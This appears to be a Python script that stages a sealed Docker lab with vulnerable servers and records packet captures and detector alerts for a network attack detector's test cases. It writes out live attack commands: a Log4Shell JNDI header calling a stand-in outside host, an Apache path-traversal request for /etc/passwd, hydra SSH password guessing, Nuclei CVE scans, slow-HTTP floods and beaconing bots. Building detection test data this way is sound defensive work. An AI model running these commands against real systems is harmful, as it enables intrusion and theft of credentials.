"""Records the network cases: real attack tools against real servers, in a Docker network without a way out.

    python cases/record/network.py ../network-attack-detector cases/network
    python cases/record/network.py ../network-attack-detector cases/network log4shell-at-the-website

The first folder is my network attack detector: github.com/Dsagar12345/network-attack-detector. For every recording,
the packets go through it, and its alerts are saved as it hands them to other programs. This needs Docker, about
5 GB of disk space, the packages of the detector, and Nuclei's templates (NUCLEI says where they are). It takes half an hour.
"""
import contextlib
import gzip
import json
import os
import pathlib
import re
import subprocess
import sys
import tempfile
import time

DETECTOR, OUT, ONLY = pathlib.Path(sys.argv[1]).resolve(), pathlib.Path(sys.argv[2]).resolve(), sys.argv[3:]
NUCLEI = pathlib.Path(os.environ.get("NUCLEI", "nuclei-templates")).resolve()       # git clone https://github.com/projectdiscovery/nuclei-templates
sys.path.insert(0, str(DETECTOR))
from detector.model import Model  # noqa: E402
from detector.rules import Rules  # noqa: E402
from detector.store import Store  # noqa: E402
from detector.watch import RULES, Detector, Sensor  # noqa: E402

NET, KALI, SCANNER = "cases-network", "detector-lab-kali", "projectdiscovery/nuclei"
# Two networks for examples, so these addresses are nobody's. Docker doesn't let them in, so they are 10.10.113 and 10.10.100 until the end
OUTSIDE = {"203.0.113.": "10.10.113.", "198.51.100.": "10.10.100."}
DATABASE = {"WORDPRESS_DB_HOST": "10.10.20.17", "WORDPRESS_DB_USER": "root", "WORDPRESS_DB_PASSWORD": "Case-8-website-2027"}
OLD_APACHE = r"""sed -i 's/Require all denied/Require all granted/; s/^#\(Include.*autoindex\)/\1/' conf/httpd.conf && printf 'LoadModule cgid_module modules/mod_cgid.so\nServerName wiki\n' >> conf/httpd.conf && httpd-foreground"""
PAGES = "cd /usr/share/nginx/html && for page in products about contact; do echo \"<h1>$page</h1>\" > $page.html; done"
SERVERS = {       # address: image, settings, and what runs there if it isn't the usual
    "10.10.20.10": ("nginx:stable-alpine", {}, None),
    "10.10.20.17": ("mariadb:11.8", {"MARIADB_ROOT_PASSWORD": DATABASE["WORDPRESS_DB_PASSWORD"]}, None),
    "10.10.20.11": ("wordpress:7.2.0-php8.4-apache", DATABASE | {"WORDPRESS_DB_NAME": "shop"}, None),
    "10.10.20.12": ("wordpress:7.0.1-php8.4-apache", DATABASE | {"WORDPRESS_DB_NAME": "blog"}, None),
    "10.10.20.13": ("tomcat:11-jre21-temurin", {}, "cp -r webapps.dist/* webapps/; catalina.sh run"),
    "10.10.20.14": ("ghcr.io/christophetd/log4shell-vulnerable-app", {}, None),
    "10.10.20.15": ("httpd:2.4.49", {}, OLD_APACHE),
    "10.10.20.16": ("detector-lab-server", {}, "exec /usr/sbin/sshd -D"),
    "10.10.10.57": (KALI, {}, "cd /tmp && touch alive && exec python3 -m http.server 8443"),
    "203.0.113.80": (KALI, {}, "cd /tmp && echo 'nothing to do' > orders.txt && exec python3 -m http.server 80"),       # gives a bot its orders
}


def docker(*words, **options):
    return subprocess.run(["docker", *words], check=True, capture_output=True, text=True, **options).stdout.strip()


def inside(text):
    """The addresses that the computers outside have in Docker."""
    for real, here in OUTSIDE.items():
        text = text.replace(real, here)
    return text


def outside(text):
    for real, here in OUTSIDE.items():
        text = re.sub(rf"\b{re.escape(here)}", real, text)
    return text


def start_servers():
    docker("network", "create", "--internal", "--subnet", "10.10.0.0/16", NET)
    for address, (image, settings, script) in SERVERS.items():
        name = "case-" + address
        some = [word for key, value in settings.items() for word in ("-e", f"{key}={value}")]
        if address == "10.10.20.17":
            some += ["--tmpfs", "/var/lib/mysql"]
        docker("run", "-d", "--name", name, "--network", NET, "--ip", inside(address), *some, *(["--entrypoint", "sh", image, "-c", script] if script else [image]))
        if address == "10.10.20.10":
            docker("exec", name, "sh", "-c", PAGES)
        if address == "10.10.20.17":
            until(lambda: docker("exec", "case-10.10.20.17", "mariadb", f"-p{DATABASE['WORDPRESS_DB_PASSWORD']}", "-e", "CREATE DATABASE IF NOT EXISTS shop; CREATE DATABASE IF NOT EXISTS blog"))
    for address, title in ("10.10.20.11", "Shop"), ("10.10.20.12", "Blog"):
        form = f"weblog_title={title}&user_name=harpreet&admin_password=Case-8-website-2027&admin_password2=Case-8-website-2027&admin_email=h@corp.example&Submit=1"
        until(lambda address=address, form=form: act("10.10.10.41", f"curl -sfL -d '{form}' 'http://{address}/wp-admin/install.php?step=2' | grep -qi 'success\\|already installed'"))


def until(what, seconds=120):
    """Tries it again until it works."""
    end = time.time() + seconds
    while True:
        try:
            return what()
        except subprocess.CalledProcessError:
            if time.time() > end:
                raise
            time.sleep(2)


def act(address, script, image=KALI, files=()):
    """Runs a script on a computer with this address."""
    name = "case-actor-" + address
    docker("run", "-d", "--rm", "--init", "--name", name, "--network", NET, "--ip", inside(address), *files, "--entrypoint", "sleep", image, "3600")
    try:
        return docker("exec", name, "sh", "-c", inside(script), timeout=900)
    finally:
        with contextlib.suppress(subprocess.CalledProcessError):
            docker("kill", name)


def nuclei(address, targets, which):
    """The scanner that both attackers and companies use. It only gets the templates for weaknesses that attackers are known to use."""
    script = f"nuclei -duc -ni -silent -nh -t /templates/http/cves -c 8 -rl 60 -timeout 4 -retries 0 {which} " + " ".join(f"-u http://{target}" for target in targets) + "; true"
    act(address, script, SCANNER, ("-v", f"{NUCLEI}:/templates:ro"))


def on(server, script):
    """Runs a script with the address of one of the servers, as if a program on it did that."""
    docker("run", "--rm", "--network", f"container:case-{server}", "--entrypoint", "sh", KALI, "-c", inside(script), timeout=900)


def log4shell(source, target):
    """Whoever writes this into a log with an old Log4j calls the address in it."""
    act(source, f"curl -s -o /dev/null --max-time 8 -H 'X-Api-Version: ${{jndi:ldap://203.0.113.30:1389/a}}' http://{target}/; true")


OURS = [address for address in SERVERS if address.startswith("10.10.20.")]
WEBSITES = ["10.10.20.10", "10.10.20.11", "10.10.20.12", "10.10.20.13:8080", "10.10.20.14:8080", "10.10.20.15"]
PORTS = "nmap -Pn -n --max-rate 200 -p 1-1000 "
KNOWN = "-tags kev"                     # the scanner's templates for weaknesses that attackers are known to use
PASSWORDS = "timeout 60 hydra -t 4 -l rohan -P /usr/share/nmap/nselib/data/passwords.lst ssh://10.10.20.16; true"
CALL = "for i in $(seq 25); do curl -s -m 4 http://%s > /dev/null; sleep 5; done"
VISITORS = "for i in $(seq 20); do ab -q -n 1500 -c 100 http://%s; sleep 1; done"

RECORDINGS = {
    # Every port
    "scan-by-the-vulnerability-scanner": lambda: act("10.10.10.53", PORTS + " ".join(OURS)),
    "scan-by-the-monitoring": lambda: act("10.10.10.58", PORTS + " ".join(OURS)),
    "scan-from-an-office-pc": lambda: act("10.10.10.42", PORTS + " ".join(OURS)),
    "scan-of-the-website": lambda: act("203.0.113.50", PORTS + "10.10.20.10"),
    "scan-of-the-suppliers-server": lambda: act("203.0.113.51", PORTS + "10.10.20.16"),
    # Hundreds of known weaknesses
    "weaknesses-by-the-vulnerability-scanner": lambda: nuclei("10.10.10.53", WEBSITES, KNOWN),
    "weaknesses-by-the-testers": lambda: nuclei("198.51.100.77", ["10.10.20.12", "10.10.20.13:8080"], KNOWN),
    "weaknesses-by-somebody-else": lambda: nuclei("198.51.100.78", ["10.10.20.12"], KNOWN),
    "weaknesses-at-the-website": lambda: nuclei("203.0.113.41", ["10.10.20.10"], KNOWN + " -severity critical"),
    "weaknesses-at-the-shop": lambda: nuclei("203.0.113.42", ["10.10.20.11"], KNOWN + " -severity critical"),
    # A single one
    "log4shell-at-the-website": lambda: log4shell("203.0.113.30", "10.10.20.10"),
    "log4shell-at-the-shop": lambda: log4shell("203.0.113.30", "10.10.20.11"),
    "log4shell-at-the-spare-parts": lambda: log4shell("203.0.113.30", "10.10.20.13:8080"),
    "log4shell-at-the-dealers": lambda: log4shell("203.0.113.30", "10.10.20.14:8080"),
    "log4shell-from-an-office-pc": lambda: log4shell("10.10.10.42", "10.10.20.10"),
    "apache-at-the-shop": lambda: nuclei("203.0.113.43", ["10.10.20.11"], "-id CVE-2021-41773"),
    "apache-at-the-wiki": lambda: act("203.0.113.43", "curl -s -o /dev/null --path-as-is http://10.10.20.15/icons/.%2e/.%2e/etc/passwd"),       # not enough steps up
    "apache-at-the-wiki-works": lambda: nuclei("203.0.113.43", ["10.10.20.15"], "-id CVE-2021-41773"),
    "wordpress-at-the-shop": lambda: nuclei("203.0.113.44", ["10.10.20.11"], "-id CVE-2026-63030"),
    "wordpress-at-the-blog": lambda: nuclei("203.0.113.44", ["10.10.20.12"], "-id CVE-2026-63030"),
    "php-at-the-shop": lambda: nuclei("203.0.113.45", ["10.10.20.11"], "-id CVE-2024-4577"),
    # Passwords
    "passwords-by-the-vulnerability-scanner": lambda: act("10.10.10.53", PASSWORDS),
    "passwords-by-a-stranger": lambda: act("203.0.113.46", PASSWORDS),
    # Many visitors
    "load-test": lambda: act("198.51.100.120", VISITORS % "10.10.20.10/products.html", "httpd:2.4.49"),
    "load-test-of-the-spare-parts": lambda: act("198.51.100.120", VISITORS % "10.10.20.13:8080/docs/", "httpd:2.4.49"),
    "slow-visitors": lambda: act("203.0.113.47", "slowhttptest -c 1000 -H -i 10 -r 200 -t GET -u http://10.10.20.10/ -x 24 -p 3 -l 60; true"),
    # Calls as regular as a clock
    "server-says-that-it-is-alive": lambda: on("10.10.20.16", CALL % "10.10.10.57:8443/alive?server=FILES01"),
    "bot-in-the-office": lambda: act("10.10.10.42", CALL % "203.0.113.80/orders.txt"),
    "bot-on-the-blog": lambda: on("10.10.20.12", CALL % "203.0.113.80/orders.txt"),
}


def record(name, act_it_out, folder):
    """The alerts of the detector for everything that happens in the network meanwhile."""
    file, bridge = folder / f"{name}.pcap", "br-" + docker("network", "inspect", NET, "-f", "{{.Id}}")[:12]
    with open(file, "wb") as out:
        dump = subprocess.Popen(["docker", "run", "--rm", "-i", "--user", "0", "--network", "host", "--cap-add", "NET_ADMIN", "--cap-add", "NET_RAW", "--name", "case-recorder",
                                 "--entrypoint", "tcpdump", "network-attack-detector", "-i", bridge, "-U", "-w", "-"], stdout=out, stderr=subprocess.DEVNULL)
        time.sleep(3)
        act_it_out()
        time.sleep(4)
        docker("kill", "--signal", "INT", "case-recorder")
        dump.wait()
    store = Store(folder / f"{name}.db")
    rules = Rules().load(RULES)
    with open(file, "rb") as packets:
        Sensor(Detector(Model(), rules), store, name, lambda text: print("  ", outside(text), flush=True)).recording(packets)
    alerts = [store.alert(alert["id"]) for alert in reversed(store.alerts())]
    text = outside(json.dumps(alerts, ensure_ascii=False))
    with open(OUT / f"{name}.json.gz", "wb") as out, gzip.GzipFile(filename="", mode="wb", fileobj=out, mtime=0) as packed:
        packed.write(text.encode())


if __name__ == "__main__":
    try:
        start_servers()
        with tempfile.TemporaryDirectory() as folder:
            for name, act_it_out in RECORDINGS.items():
                if not ONLY or name in ONLY:
                    print(name, flush=True)
                    record(name, act_it_out, pathlib.Path(folder))
    finally:
        for name in docker("ps", "-aq", "--filter", "name=case-").split():
            docker("rm", "-f", "-v", name)
        with contextlib.suppress(subprocess.CalledProcessError):
            docker("network", "rm", NET)
